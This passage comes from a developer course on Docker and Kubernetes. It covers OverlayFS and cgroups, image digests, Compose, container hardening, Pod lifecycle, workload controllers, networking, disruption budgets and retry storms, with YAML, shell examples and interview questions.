1. **OverlayFS (`lowerdir` + `upperdir` → `merged`)**: Every image layer is a read-only `lowerdir`. Your container's writable layer is an empty `upperdir`. When you modify a file from an image layer, OverlayFS performs **copy-on-write (CoW)**: it copies the entire file into `upperdir` first, then edits the copy. Deleting a lower file writes a special **whiteout** marker in `upperdir` — which is why `rm` in a later Dockerfile layer never reclaims image bytes!
2. **Namespaces**: `pid` (process IDs), `mnt` (mount points), `net` (NICs, loopback, iptables), `uts` (hostname), `ipc` (shared memory), `user` (UID mapping), and `cgroup` (cgroup hierarchy view).
3. **cgroups v2**: Tracks CPU via `cpu.max` (`quota period`, e.g. `50000 100000` = 50 ms of CPU per 100 ms window) and memory via `memory.max` + `memory.current`.

> **Analogy** 🪟
>
> **Picture it — stacked overhead transparencies**
>
> Each read-only image layer is a printed transparency sheet. The container gets one blank sheet (`upperdir`) on top. To edit a diagram on a lower sheet, you trace it onto your top sheet and erase there; to hide a lower item, you stick opaque tape (a whiteout) over it without altering the sheet underneath.

> **Interactive animation:** `container-lifecycle` — rendered by the page script in the HTML version.

### Why CPU limits cause unexpected tail latency

Suppose a 4-thread web server has a CPU limit of `500m` (`50 ms` per `100 ms` CFS period). If all 4 threads burst simultaneously, they burn through the entire `50 ms` quota in just `12.5 ms` of wall-clock time — and the kernel **freezes all 4 threads for the remaining `87.5 ms`** until the next period! That single pause turns a 15 ms p99 request into a 102 ms outlier.

```python
# Simulate CFS CPU throttling on a multi-threaded burst
quota_ms = 50       # 500m CPU limit = 50ms per 100ms period
period_ms = 100
active_threads = 4

wall_ms_before_throttle = quota_ms / active_threads
frozen_ms = period_ms - wall_ms_before_throttle

print(f"Quota exhausted in: {wall_ms_before_throttle:.1f} ms")   # Quota exhausted in: 12.5 ms
print(f"Threads frozen for: {frozen_ms:.1f} ms")                 # Threads frozen for: 87.5 ms
```

```bash
# Inspect CPU throttling counters inside a cgroup v2 container
cat /sys/fs/cgroup/cpu.stat
# usage_usec 18429100
# nr_periods 420
# nr_throttled 98
# throttled_usec 4120000
```

- **Strength — instant container startup and shared page cache** Because 20 containers from the same base image share the same read-only `lowerdir` files, Linux loads shared libraries into RAM only once.
- **Weakness — heavy writes inside OverlayFS are slow** Copy-on-write on large files (like SQLite or Postgres data files) inside the container filesystem causes severe write amplification; always put write-heavy data on a **volume** (which bypasses OverlayFS).

> **Interview**
>
> **What interviewers probe:** "Why does your app get CPU-throttled in Kubernetes even when Grafana shows average CPU usage at only 25% of its limit?" Because average CPU is measured over 15–60 seconds, while Linux CFS enforces CPU quotas over **100 ms slices**. Short multi-threaded bursts exhaust a 100 ms slice in milliseconds and get frozen for the rest of the slice.

**Interview question**

*You run `rm -rf /tmp/huge-cache` in a new `RUN` step of your Dockerfile, yet the final image size does not decrease by a single byte. Explain why using OverlayFS.*

Each `RUN` instruction commits a new read-only layer. In OverlayFS, removing a file that exists in a lower layer does not erase it from that lower layer; it creates a tiny whiteout entry (a `0/0` character device) in the upper layer that hides the file from the merged view. The bytes remain in the lower layer and are still pushed and pulled over the network.

**Answer — inspect OverlayFS whiteout effect**

```python
layers_mb = {"base": 80, "download_archive": 200, "rm_archive_whiteout": 0}
visible_disk_mb = 80
actual_image_mb = sum(layers_mb.values())
print(f"Visible: {visible_disk_mb} MB, Shipped: {actual_image_mb} MB")
# Visible: 80 MB, Shipped: 280 MB
```

<a id="19-registries-digests"></a>

## 19. Registries, Tags, Content Digests & Multi-Arch Builds

- **Tag** `mutable pointer` <!-- ok -->
- **Digest** `immutable sha256:...` <!-- great -->
- **Multi-arch** `OCI image index (amd64 + arm64)` <!-- great -->

An OCI container image in a registry (GHCR, ECR, Docker Hub, Artifact Registry) is a content-addressed Merkle tree made of three objects: a **manifest** (JSON listing the config and layer digests), a **config blob** (env, entrypoint, arch), and compressed **layer blobs**. A **tag** like `:latest` or `:1.4` is just a *mutable pointer* that anyone with push permission can overwrite tomorrow. A **digest** (`@sha256:9f2c...`) is the cryptographic hash of the manifest — it can never silently change.

Modern developer laptops run `linux/arm64` (Apple Silicon), while many cloud clusters run `linux/amd64` (x86_64) or Graviton `linux/arm64`. Building with `docker buildx build --platform linux/amd64,linux/arm64 --push` publishes a single **OCI image index** (manifest list) so every laptop and cluster node automatically pulls its native architecture.

> **Analogy** 🏷️
>
> **Picture it — a sticky note vs a fingerprint**
>
> A tag (`:v2` or `:latest`) is a sticky note on a folder — someone can move it to a different folder tomorrow. A digest (`@sha256:...`) is the fingerprint of the exact contents inside; if a single byte changes, the fingerprint no longer matches.

> **Interactive animation:** `registry-push` — rendered by the page script in the HTML version.

```bash
# Build and push a multi-arch image for both Apple Silicon and x86_64 servers
docker buildx build \
  --platform linux/amd64,linux/arm64 \
  -t ghcr.io/acme/api:1.4.2 \
  --push .
# => pushing manifest for ghcr.io/acme/api:1.4.2@sha256:7d3e9f... done

# Inspect the multi-arch OCI manifest index
docker buildx imagetools inspect ghcr.io/acme/api:1.4.2
# Name:      ghcr.io/acme/api:1.4.2
# MediaType: application/vnd.oci.image.index.v1+json
# Digest:    sha256:7d3e9f8c...
# Manifests:
#   Platform: linux/amd64   Digest: sha256:11aa22...
#   Platform: linux/arm64   Digest: sha256:33bb44...
```

- **Strength — reproducible rollouts and cross-platform teams** Pinning production manifests to `@sha256:...` guarantees that a Pod scaling up at 3 AM pulls the *exact* same bytes as the Pods already running.
- **Weakness — cross-arch QEMU emulation is slow in CI** Building `arm64` on an `amd64` GitHub runner via QEMU can be 5–10x slower; for compiled languages (Go/Rust), cross-compile natively in the builder stage (`GOARCH=$TARGETARCH`), or use native ARM runners.

> **Warning**
>
> **Never deploy `:latest` (or any mutable tag like `:main`) to production.** If a node restarts and pulls `:latest`, half your fleet can silently end up running v2 while the other half runs v1, and `kubectl rollout undo` cannot even roll back reliably.

**Interview question**

*You built an image on your M3 MacBook (`docker build -t acme/api:1.0 .`), pushed it to ECR, and deployed it to an x86_64 EKS cluster. The Pod immediately enters `CrashLoopBackOff` with `exec /app/server: exec format error`. Why?*

`docker build` defaulted to your host's architecture (`linux/arm64`). When the x86_64 Linux kernel tried to execute an ARM64 ELF binary, it rejected it with `ENOEXEC` (`exec format error`). Fix it by building with `docker buildx build --platform linux/amd64,linux/arm64 --push` (and preferably building all production images in CI, not on developer laptops).

**Answer — validate image reference pins a digest**

```python
def is_pinned(image_ref):
    return "@sha256:" in image_ref

print(is_pinned("ghcr.io/acme/api:latest"))                    # False
print(is_pinned("ghcr.io/acme/api:1.4.2@sha256:7d3e9f8c"))     # True
```

<a id="20-local-microservices"></a>

## 20. Local Microservices with Compose

- **Service DNS** `http://payments:8001` <!-- great -->
- **Optional services** `profiles: [debug, workers]` <!-- good -->
- **Fast dev loop** `docker compose watch` <!-- great -->

Running one container locally is easy; running four collaborating microservices plus Postgres, Redis, and a queue without melting your laptop requires three Compose features most developers overlook:

1. **User-defined networks & internal DNS**: Services on the same network resolve each other by service name (`orders` calls `http://payments:8001`) while keeping internal ports *unpublished* from the host (`expose` instead of `ports`) so you avoid host port collisions.
2. **Compose Profiles (`profiles`)**: Mark heavy optional services (e.g., Jaeger, Grafana, seeders) with `profiles: ["observability"]` so `docker compose up` stays fast by default, and `docker compose --profile observability up` turns them on only when needed.
3. **Compose Watch (`develop.watch`)**: Syncs code edits directly into a running container or triggers targeted rebuilds automatically when `package.json` changes — far cleaner than brittle host bind mounts.

> **Analogy** 🏙️
>
> **Picture it — a miniature city on your desk**
>
> Every microservice has its own street address on a private road network, optional power plants (profiles) only switch on when you flip their breaker, and healthchecks ensure the bank opens before the shops start sending customers there.

> **Interactive animation:** `service-topology` — rendered by the page script in the HTML version.

```yaml
services:
  gateway:
    build: ./gateway
    ports:
      - "8080:8080"
    environment:
      ORDERS_URL: http://orders:8000
    depends_on:
      orders:
        condition: service_healthy

  orders:
    build: ./orders
    expose: ["8000"]            # Internal-only: reachable by gateway, not host
    healthcheck:
      test: ["CMD", "curl", "-f", "http://localhost:8000/healthz"]
      interval: 5s
      retries: 5
    develop:
      watch:
        - action: sync
          path: ./orders/src
          target: /app/src
        - action: rebuild
          path: ./orders/requirements.txt

  jaeger:
    image: jaegertracing/all-in-one:1.60
    profiles: ["observability"]
    ports:
      - "16686:16686"
```

```bash
# Start core services with live code sync
docker compose watch
# [+] Running 2/2
#  ✔ Container dev-orders-1   Healthy
#  ✔ Container dev-gateway-1  Started
# Watch enabled — syncing ./orders/src -> /app/src

# Opt in to tracing UI when debugging a slow call
docker compose --profile observability up -d jaeger
# [+] Running 1/1
#  ✔ Container dev-jaeger-1   Started
```

- **Strength — realistic multi-service integration locally** You catch serialization, timeout, and network bugs on your laptop instead of waiting for staging.
- **Weakness — RAM ceiling on laptops** Running 15 services locally does not scale; once a company grows past ~5–8 services, point local services at a shared dev cluster (using tools like Telepresence or Mirrord) instead of running the whole company on one MacBook.

> **Warning**
>
> **Never hardcode `localhost:8000` for service-to-service URLs.** Inside container A, `localhost` is container A — not container B. Always inject service URLs via environment variables (`ORDERS_URL=http://orders:8000`).

**Interview question**

*In a Compose stack with `gateway` and `orders`, `gateway` fails with `ECONNREFUSED 127.0.0.1:8000`, even though `orders` exposes port `8000`. Why?*

`gateway` is calling `localhost:8000` (`127.0.0.1`), which loops back to `gateway`'s own network namespace. Because each container gets its own network namespace, `gateway` must call `http://orders:8000` using Compose's embedded DNS server.

**Answer — resolve service URL from environment with safe fallback**

```python
import os

orders_url = os.environ.get("ORDERS_URL", "http://orders:8000")
print("Calling:", orders_url)   # Calling: http://orders:8000
```

<a id="21-production-containers"></a>

## 21. Hardening Production Containers

- **User** `runAsNonRoot: true` <!-- great -->
- **Filesystem** `readOnlyRootFilesystem: true` <!-- great -->
- **Capabilities** `drop: [ALL]` <!-- great -->
- **Base image** `distroless / Chainguard / slim` <!-- great -->

A default container runs as `root` (UID 0), has a writable root filesystem, carries dozens of Linux capabilities (`CAP_NET_RAW`, `CAP_CHOWN`), and ships a shell (`sh`/`bash`) plus package managers. If an attacker finds an RCE vulnerability in your web framework, those defaults turn a minor bug into full compromise.

Hardening a production container takes five concrete rules that cost almost zero developer effort:

1. **Minimal or distroless base image**: Use `gcr.io/distroless/*` or pinned `-slim`/`-alpine` images with no shell or package manager.
2. **Non-root user**: Set `USER 10001` in the Dockerfile *and* enforce `runAsNonRoot: true` in Kubernetes `securityContext`.
3. **Read-only root filesystem**: Set `readOnlyRootFilesystem: true` and mount an explicit `emptyDir` at `/tmp` for any temporary files your app writes.
4. **Drop all Linux capabilities**: Set `capabilities: { drop: ["ALL"] }` and `allowPrivilegeEscalation: false`.
5. **Default seccomp profile**: Enable `seccompProfile: { type: RuntimeDefault }` to block ~40 dangerous kernel syscalls (`ptrace`, `mount`, `reboot`).

> **Analogy** 🏦
>
> **Picture it — a bank teller behind reinforced glass**
>
> The teller (your app process) only gets the exact drawer of cash they need (`/tmp` writable), cannot unlock the vault (`drop: ALL`), cannot remodel the lobby (`readOnlyRootFilesystem`), and has no spare keys (`runAsNonRoot`).

```yaml
# Hardened Kubernetes Pod securityContext — safe default for almost every app
spec:
  securityContext:
    runAsNonRoot: true
    runAsUser: 10001
    fsGroup: 10001
    seccompProfile:
      type: RuntimeDefault
  containers:
    - name: api
      image: ghcr.io/acme/api@sha256:7d3e9f8c...
      securityContext:
        allowPrivilegeEscalation: false
        readOnlyRootFilesystem: true
        capabilities:
          drop: ["ALL"]
      volumeMounts:
        - name: tmp
          mountPath: /tmp
  volumes:
    - name: tmp
      emptyDir:
        sizeLimit: 100Mi
```

```bash
# Verify a container image has no critical CVEs and runs non-root
trivy image --severity HIGH,CRITICAL --exit-code 1 ghcr.io/acme/api:1.4.2
# ghcr.io/acme/api:1.4.2 (debian 12.8)
# Total: 0 (HIGH: 0, CRITICAL: 0)
```

- **Strength — massive blast-radius reduction** Even if an attacker achieves code execution inside your app, they cannot write binaries to disk, install tools, escalate to root, or pivot easily.
- **Weakness — apps that write to local directories break until configured** Legacy libraries that write caches to `/app/.cache` or `/var/tmp` will throw `EROFS: read-only file system` until you point `TMPDIR` or mount an `emptyDir`.

> **Warning**
>
> **Never use `privileged: true` in an application Pod.** A privileged container disables seccomp, grants every Linux capability, and exposes host devices — it is effectively root on the host node.

**Interview question**

*You enabled `readOnlyRootFilesystem: true` on your Python FastAPI Pod and it now crashes with `OSError: [Errno 30] Read-only file system: '/tmp/tmp8a3f'`. Should you revert `readOnlyRootFilesystem`?*

No. Keep `readOnlyRootFilesystem: true` so the container binary and OS directories remain immutable, and mount a size-limited `emptyDir` volume at `/tmp` (with `sizeLimit: 100Mi`). That gives temporary scratch space to Python/libraries while still preventing attackers from modifying `/app` or `/usr/bin` and capping disk usage.

**Answer — audit a container spec against the 4 hardening rules**

```python
sec = {
    "runAsNonRoot": True,
    "readOnlyRootFilesystem": True,
    "allowPrivilegeEscalation": False,
    "drop_all_caps": True,
}
failed = [k for k, v in sec.items() if (k == "allowPrivilegeEscalation" and v) or (k != "allowPrivilegeEscalation" and not v)]
print("Hardening failures:", failed)   # Hardening failures: []
```

<a id="unit-6"></a>

## Unit 6 — Kubernetes in Depth for Developers

How the control plane schedules and terminates your Pods, which workload controller to choose beyond Deployments, how packets and DNS actually flow, how to survive node drains and cascading failures, and how to autoscale and package manifests cleanly.

<a id="22-k8s-architecture"></a>

## 22. Kubernetes Control Plane & Pod Lifecycle

- **Brain** `API Server + etcd` <!-- great -->
- **Node agent** `kubelet + containerd` <!-- good -->
- **Termination** `preStop → SIGTERM → SIGKILL` <!-- great -->

In §9 you saw the reconciliation loop from the outside. Inside a cluster, five components execute every `kubectl apply`:

1. **API Server (`kube-apiserver`)**: The single front door — authenticates, authorizes (RBAC), runs admission webhooks, validates schemas, and reads/writes `etcd`. Nothing talks to `etcd` directly.
2. **`etcd`**: Distributed Raft key-value store holding all desired and reported cluster state.
3. **Controller Manager**: Runs built-in loops (Deployment, ReplicaSet, Endpoints, Job, Node).
4. **Scheduler (`kube-scheduler`)**: Watches unscheduled Pods (`nodeName == ""`), filters nodes that satisfy requests/taints/affinity, scores them, and binds each Pod to a node.
5. **`kubelet` (on each worker node)**: Watches Pods bound to its node, calls the container runtime (`containerd`) to pull images and start containers, runs probes, and reports Pod status back.

### Zero-downtime Pod termination sequence

When a Pod is deleted during a rolling update, two things happen **in parallel**: `kube-proxy`/Ingress controllers remove the Pod's IP from load balancers, *and* `kubelet` sends `SIGTERM` to your container. Because removing the IP across all nodes can take 1–3 seconds, your app may still receive new HTTP requests for a moment *after* `SIGTERM` arrives! Adding a short `preStop` sleep (`5s`) ensures the Pod drains traffic cleanly without returning `502 Bad Gateway`.

> **Analogy** 🚦
>
> **Picture it — closing a tollbooth lane**
>
> You turn the overhead lane light red (`Endpoints` removal) and wait five seconds (`preStop`) for cars already in the lane to pass through before dropping the barrier (`SIGTERM`).

> **Interactive animation:** `pod-lifecycle` — rendered by the page script in the HTML version.

```yaml
spec:
  terminationGracePeriodSeconds: 35
  containers:
    - name: api
      image: ghcr.io/acme/api@sha256:7d3e9f8c...
      lifecycle:
        preStop:
          exec:
            command: ["/bin/sh", "-c", "sleep 5"]
```

```bash
# Watch exact Pod phase transitions during a rollout
kubectl get pods -l app=api -w
# NAME                  READY   STATUS        RESTARTS   AGE
# api-7f8b9c-abc12      0/1     Pending       0          0s
# api-7f8b9c-abc12      0/1     ContainerCreating   0    1s
# api-7f8b9c-abc12      1/1     Running       0          6s
# api-5d4a1b-xyz99      1/1     Terminating   0          3d
```

- **Strength — decoupled, fault-tolerant architecture** Because every component only watches the API server, the scheduler or controller manager can restart without killing a single running Pod.
- **Weakness — eventual consistency during termination** Without `preStop` + graceful `SIGTERM` handling, rolling updates under high traffic routinely cause 0.1% `502`/`ECONNRESET` errors.

> **Interview**
>
> **What interviewers probe:** "Why do we still see occasional 502 errors during rolling updates even though we set `maxUnavailable: 0` and handle `SIGTERM`?" Because `EndpointSlice` propagation to `kube-proxy` and the Ingress controller is asynchronous and races against `kubelet` sending `SIGTERM`. A 5-second `preStop` hook (while the Pod still serves in-flight requests) closes the race window.

**Interview question**

*A Pod is stuck in `Terminating` for 30 seconds on every deploy and then exits with code 137. Walk through the timeline of what happened.*

At `t=0s`, Kubernetes sets `deletionTimestamp` and sends `SIGTERM` to PID 1. Either PID 1 is `/bin/sh` (shell-form `CMD`) which ignores `SIGTERM`, or the application didn't register a `SIGTERM` handler (or hung waiting for an idle DB connection). At `t=30s` (`terminationGracePeriodSeconds`), `kubelet` gives up and sends `SIGKILL`, resulting in exit code `137`.

**Answer — calculate total shutdown budget**

```python
pre_stop_sec = 5
drain_sec = 20
grace_period_sec = 35
safe = (pre_stop_sec + drain_sec) < grace_period_sec
print(f"Budget: {pre_stop_sec + drain_sec}s / {grace_period_sec}s -> safe={safe}")
# Budget: 25s / 35s -> safe=True
```

<a id="23-k8s-workloads"></a>

## 23. Beyond Deployments: Jobs, CronJobs, StatefulSets & DaemonSets

- **Deployment** `stateless web/worker` <!-- great -->
- **Job / CronJob** `run-to-completion tasks` <!-- great -->
- **StatefulSet** `stable identity + per-pod disk` <!-- good -->
- **DaemonSet** `one pod per node` <!-- ok -->

Deployments assume every replica is identical and interchangeable. Four other built-in controllers handle workloads that do not fit that mold:

1. **Job**: Runs one or more Pods until a target number succeed (`completions`), retrying failures up to `backoffLimit`. Ideal for database migrations, backfills, or batch exports.
2. **CronJob**: Creates a `Job` on a cron schedule (`0 2 * * *`). Always set `concurrencyPolicy: Forbid` if overlapping runs would corrupt data.
3. **StatefulSet**: Gives each Pod a stable ordinal hostname (`kafka-0`, `kafka-1`, `kafka-2`), ordered startup/teardown, and its own dedicated `PersistentVolumeClaim` (`volumeClaimTemplates`). Used for databases, queues, and consensus clusters.
4. **DaemonSet**: Runs exactly one Pod on every matching node — used by platform teams for log shippers (Fluent Bit), metrics agents (Node Exporter), and CNI plugins.

> **Analogy** 🧰
>
> **Picture it — hiring staff for different roles**
>
> **Deployments** are interchangeable cashiers; **Jobs** are a moving crew hired to finish one task and leave; **CronJobs** are the nightly cleaning crew; **StatefulSets** are assigned-desk specialists who keep their own filing cabinet; **DaemonSets** are one security guard posted on every floor.

```yaml
# CronJob for nightly report generation — safe concurrency & history limits
apiVersion: batch/v1
kind: CronJob
metadata:
  name: nightly-billing-summary
spec:
  schedule: "0 2 * * *"
  concurrencyPolicy: Forbid
  successfulJobsHistoryLimit: 3
  failedJobsHistoryLimit: 3
  jobTemplate:
    spec:
      backoffLimit: 2
      activeDeadlineSeconds: 600
      template:
        spec:
          restartPolicy: OnFailure
          containers:
            - name: billing
              image: ghcr.io/acme/billing@sha256:7d3e9f8c...
              command: ["python", "-m", "billing.nightly"]
```

```bash
# Trigger a CronJob manually right now for testing
kubectl create job --from=cronjob/nightly-billing-summary manual-test-1
# job.batch/manual-test-1 created

kubectl logs job/manual-test-1
# Processed 1,420 invoices in 8.4s
```

- **Strength — the right lifecycle semantics out of the box** Jobs stop when done instead of crash-looping; StatefulSets preserve per-node identity across restarts.
- **Weakness — StatefulSets are not a free managed database** Running Postgres in a StatefulSet still leaves you owning backups, point-in-time recovery, failover, and upgrades. For most product teams, managed databases (RDS, Cloud SQL) beat self-hosting in Kubernetes.

> **Warning**
>
> **Always make `Job` and `CronJob` code idempotent.** Because Kubernetes guarantees *at-least-once* execution (a node can die right after your Job commits work but before reporting success), re-running the same Job must not double-charge a customer.

**Interview question**

*Why shouldn't you run a database schema migration as an `initContainer` on a 10-replica `Deployment`?*

All 10 Pods start simultaneously and run the `initContainer` in parallel, causing lock contention or race conditions on the migration table. Worse, every future Pod scale-up or node restart re-runs the migration script. Run migrations once per release as a dedicated **Kubernetes Job** (e.g., a Helm `pre-upgrade` hook or Argo CD `PreSync` hook) before the Deployment rolls out.

**Answer — select the right Kubernetes workload controller**

```python
def pick_controller(stateless, runs_to_completion, scheduled, per_node):
    if per_node:
        return "DaemonSet"
    if runs_to_completion:
        return "CronJob" if scheduled else "Job"
    return "Deployment" if stateless else "StatefulSet"

print(pick_controller(True, False, False, False))   # Deployment
print(pick_controller(True, True, True, False))     # CronJob
print(pick_controller(False, False, False, False))  # StatefulSet
```

<a id="24-k8s-networking-deep"></a>

## 24. Kubernetes Networking, CoreDNS, kube-proxy & NetworkPolicies

- **Pod network** `flat L3, every Pod has its own IP` <!-- great -->
- **DNS** `<svc>.<ns>.svc.cluster.local` <!-- great -->
- **Default security** `all pods can talk to all pods` <!-- bad -->

In §12 you wired a `Service` and `Ingress`. Under the hood, Kubernetes enforces a flat networking model: every Pod gets a unique cluster-routable IP (assigned by the CNI plugin like Cilium or Calico) and can reach any other Pod IP without NAT.

1. **CoreDNS**: Resolves `orders-api` using `/etc/resolv.conf` search domains (`prod.svc.cluster.local`, `svc.cluster.local`, `cluster.local`). Note that calling external domains like `api.stripe.com` without a trailing dot can trigger 4 extra DNS lookups if `ndots: 5` is left at default!
2. **`kube-proxy` (or Cilium eBPF)**: Watches `EndpointSlice` objects and programs node-level packet forwarding rules (`iptables`, `IPVS`, or `eBPF`) so traffic sent to a Service's virtual `ClusterIP` is load-balanced directly to healthy Pod IPs.
3. **NetworkPolicy**: By default, *any* Pod in *any* namespace (even a compromised dev tool) can connect to your production payment service. A **NetworkPolicy** acts as a declarative L3/L4 firewall restricting which Pods may send ingress or egress traffic.

> **Analogy** 🛂
>
> **Picture it — an open-plan office vs keycard-locked rooms**
>
> By default, a Kubernetes cluster is an open-plan office where anyone in the building can walk up to any desk. A `NetworkPolicy` puts a keycard reader on the billing room door so *only* the checkout service can walk in.

> **Interactive animation:** `k8s-networking` — rendered by the page script in the HTML version.

```yaml
# Default-deny ingress, then allow ONLY checkout pods to reach payments:8000
apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata:
  name: payments-allow-checkout
  namespace: prod
spec:
  podSelector:
    matchLabels:
      app: payments
  policyTypes: [Ingress]
  ingress:
    - from:
        - podSelector:
            matchLabels:
              app: checkout
      ports:
        - protocol: TCP
          port: 8000
```

```bash
# Test DNS and TCP connectivity from a temporary debug pod
kubectl run netshoot --rm -it --image=nicolaka/netshoot -- nslookup orders-api.prod.svc.cluster.local
# Server:   10.96.0.10
# Address:  10.96.0.10#53
# Name:     orders-api.prod.svc.cluster.local
# Address:  10.96.42.18
```

- **Strength — zero-trust segmentation in YAML** Even if a front-end or utility Pod is compromised, `NetworkPolicy` blocks lateral movement to internal databases and billing APIs.
- **Weakness — `Service` L4 load balancing breaks gRPC / HTTP/2 multiplexing** Because `kube-proxy` balances per *TCP connection* (L4), a single long-lived HTTP/2 or gRPC connection pins 100% of requests to one backend Pod! Use headless Services (`clusterIP: None`) with client-side load balancing, or an L7 proxy/service mesh (Envoy, Linkerd, Istio).

> **Interview**
>
> **What interviewers probe:** "You scaled your gRPC backend from 1 Pod to 10 Pods, yet 100% of traffic still hits Pod #1. Why?" Because gRPC multiplexes all RPCs over one long-lived HTTP/2 TCP connection, and a Kubernetes `ClusterIP` Service only load-balances when a *new* TCP connection opens (L4). You need L7 load balancing (service mesh / Envoy) or client-side DNS balancing against a headless Service.

**Interview question**

*You added a `NetworkPolicy` to restrict egress on your API Pods to Postgres only, and suddenly every external HTTP call fails with `Could not resolve host`. What did you forget to allow?*

DNS! Blocking all egress without explicitly allowing UDP/TCP port `53` to `kube-dns` (CoreDNS in `kube-system`) prevents Pods from resolving any hostname — internal or external.

**Answer — inspect `ndots: 5` DNS search expansion**

```python
search_domains = ["prod.svc.cluster.local", "svc.cluster.local", "cluster.local"]
host = "api.stripe.com"  # 2 dots < ndots(5), so search domains are tried first!
lookups = [f"{host}.{d}" for d in search_domains] + [host]
for i, q in enumerate(lookups, 1):
    print(f"Lookup {i}: {q}")
# Lookup 1: api.stripe.com.prod.svc.cluster.local
# Lookup 2: api.stripe.com.svc.cluster.local
# Lookup 3: api.stripe.com.cluster.local
# Lookup 4: api.stripe.com
```

<a id="25-k8s-storage-scheduling"></a>

## 25. Storage, Scheduling, Affinity, Taints & PDBs

- **Storage** `PVC → StorageClass → PV` <!-- good -->
- **High availability** `topologySpreadConstraints` <!-- great -->
- **Safe drains** `PodDisruptionBudget (PDB)` <!-- great -->

When a cloud provider upgrades Kubernetes or replaces a node, it **drains** all Pods off that node. Three Kubernetes controls protect your service from going down during node maintenance or zone outages:

1. **PodDisruptionBudget (`PDB`)**: Tells Kubernetes the minimum number of Pods that *must* remain available during voluntary disruptions (`minAvailable: 2` or `maxUnavailable: 1`). Node drains pause until replacement Pods are Ready.
2. **Topology Spread Constraints**: Spreads your replicas evenly across Availability Zones (`topology.kubernetes.io/zone`) and nodes so one zone outage or bad node never takes out all 3 replicas at once.
3. **PersistentVolumeClaims (`PVC`)**: Developers request storage abstractly via a `PVC`; a `StorageClass` dynamically provisions a cloud disk (`PV`, like AWS EBS). Beware: most cloud block volumes are **single-AZ** and `ReadWriteOnce` — if a Pod tries to schedule onto a node in a different AZ, it stays stuck `Pending`!

> **Analogy** 🥚
>
> **Picture it — not putting all your eggs in one basket**
>
> `topologySpreadConstraints` puts one egg in each basket (availability zone). A `PodDisruptionBudget` tells the mover: "Never pick up two baskets at the same time."

> **Interactive animation:** `pvc-pending` — rendered by the page script in the HTML version.

```yaml
# Guarantee at least 2 pods stay up during node upgrades / drains
apiVersion: policy/v1
kind: PodDisruptionBudget
metadata:
  name: orders-api-pdb
spec:
  minAvailable: 2
  selector:
    matchLabels:
      app: orders-api
---
# Spread replicas across Availability Zones inside Deployment spec.template.spec
topologySpreadConstraints:
  - maxSkew: 1
    topologyKey: topology.kubernetes.io/zone
    whenUnsatisfiable: ScheduleAnyway
    labelSelector:
      matchLabels:
        app: orders-api
```

```bash
# Check active disruption budgets and how many pods can be safely evicted right now
kubectl get pdb
# NAME             MIN AVAILABLE   MAX UNAVAILABLE   ALLOWED DISRUPTIONS   AGE
# orders-api-pdb   2               N/A               1                     12d
```

- **Strength — zero-outage cluster upgrades** PDBs plus zone spread let platform teams upgrade nodes during business hours without paging application developers.
- **Weakness — bad PDBs block cluster upgrades forever** Setting `minAvailable: 1` on a `replicas: 1` Deployment gives `ALLOWED DISRUPTIONS: 0`, permanently wedging node drains! Always ensure `replicas > minAvailable` (or use `maxUnavailable: 1` with `replicas >= 2`).

> **Warning**
>
> **Never set `minAvailable: 100%` or `maxUnavailable: 0` on a PDB.** That forbids Kubernetes from evicting your Pod even during urgent security patching of the underlying node.

**Interview question**

*Your StatefulSet Pod with an AWS EBS `PersistentVolumeClaim` is stuck in `Pending` after a node failure, even though the cluster has 10 idle nodes. What is the most likely reason?*

EBS volumes are pinned to a single Availability Zone (e.g., `us-east-1a`). If the 10 idle nodes are in `us-east-1b` and `us-east-1c`, the scheduler cannot bind the Pod there because the volume cannot attach across zones (`volume node affinity conflict`). Ensure your StorageClass uses `volumeBindingMode: WaitForFirstConsumer` and that your node group can autoscale in every AZ where stateful Pods run.

**Answer — validate a PDB won't block node drains**

```python
def allowed_disruptions(replicas, min_available):
    return max(0, replicas - min_available)

print("replicas=3, min=2 -> allowed:", allowed_disruptions(3, 2))   # replicas=3, min=2 -> allowed: 1
print("replicas=1, min=1 -> allowed:", allowed_disruptions(1, 1))   # replicas=1, min=1 -> allowed: 0
```

<a id="26-k8s-microservices"></a>

## 26. Microservices in Kubernetes & Cascading Failures

- **Timeouts** `mandatory on every call` <!-- great -->
- **Retries** `exponential backoff + jitter` <!-- great -->
- **Idempotency** `required before retrying writes` <!-- great -->

In a monolith, a slow function slows one thread. In Kubernetes microservices, a slow downstream service (`inventory`) without timeouts ties up every worker thread in `orders`, which ties up `gateway`, taking down the entire site — a **cascading failure**. Worse, naive immediate retries (`for i in range(3): requests.get(...)`) amplify traffic by 3x–9x across a call chain, creating a **retry storm** that prevents the struggling service from ever recovering.

Three developer-level patterns stop cascading failures:

1. **Bounded timeouts & deadline propagation**: Every outbound HTTP/gRPC client must set connect + read timeouts smaller than the caller's remaining budget.
2. **Exponential backoff with jitter + retry budgets**: Spread retries randomly over time and cap retries to idempotent operations (or attach an `Idempotency-Key` header).
3. **Circuit breakers & bulkheads**: Stop calling a failing dependency temporarily so it can recover, and isolate thread/connection pools per downstream service.

> **Analogy** ⚡
>
> **Picture it — a household circuit breaker**
>
> When a toaster shorts out, the kitchen breaker trips so the rest of the house keeps power and the wiring doesn't catch fire. Without a circuit breaker, one failing downstream API burns down every upstream service calling it.

> **Interactive animation:** `cascading-failure` — rendered by the page script in the HTML version.

```python
import random

# Deterministic demo of exponential backoff with full jitter
rng = random.Random(42)
base_ms, cap_ms = 100, 2000

for attempt in range(1, 5):
    ceiling = min(cap_ms, base_ms * (2 ** (attempt - 1)))
    delay = round(rng.uniform(0, ceiling), 1)
    print(f"Attempt {attempt}: ceiling={ceiling}ms -> sleep {delay}ms")
# Attempt 1: ceiling=100ms -> sleep 63.9ms
# Attempt 2: ceiling=200ms -> sleep 5.0ms
# Attempt 3: ceiling=400ms -> sleep 110.0ms
# Attempt 4: ceiling=800ms -> sleep 178.6ms
```

- **Strength — graceful degradation instead of total outage** When `recommendations` is slow, `checkout` trips its breaker, returns a cached fallback, and keeps taking payments.
- **Weakness — service meshes add latency and complexity** Don't install Istio on day one just for retries; fix timeouts, jitter, and idempotency in your application HTTP client first.

> **Warning**
>
> **Never retry `POST /charge` without an idempotency key.** If the payment succeeded on the server and only the HTTP response timed out, a blind retry charges the customer twice.

**Interview question**

*Service A calls Service B (with 3 retries), and Service B calls Service C (with 3 retries). Service C starts timing out. How many attempts hit Service C for a single incoming user request?*

Up to `4 × 4 = 16` attempts (`1 initial + 3 retries` at each layer)! Across 3 layers, that explodes to `4³ = 64x` load amplification — a classic retry storm. Only retry at *one* layer (or enforce a strict retry budget of ≤10% extra traffic) and propagate request deadlines downward.

**Answer — compute retry amplification across service hops**

```python
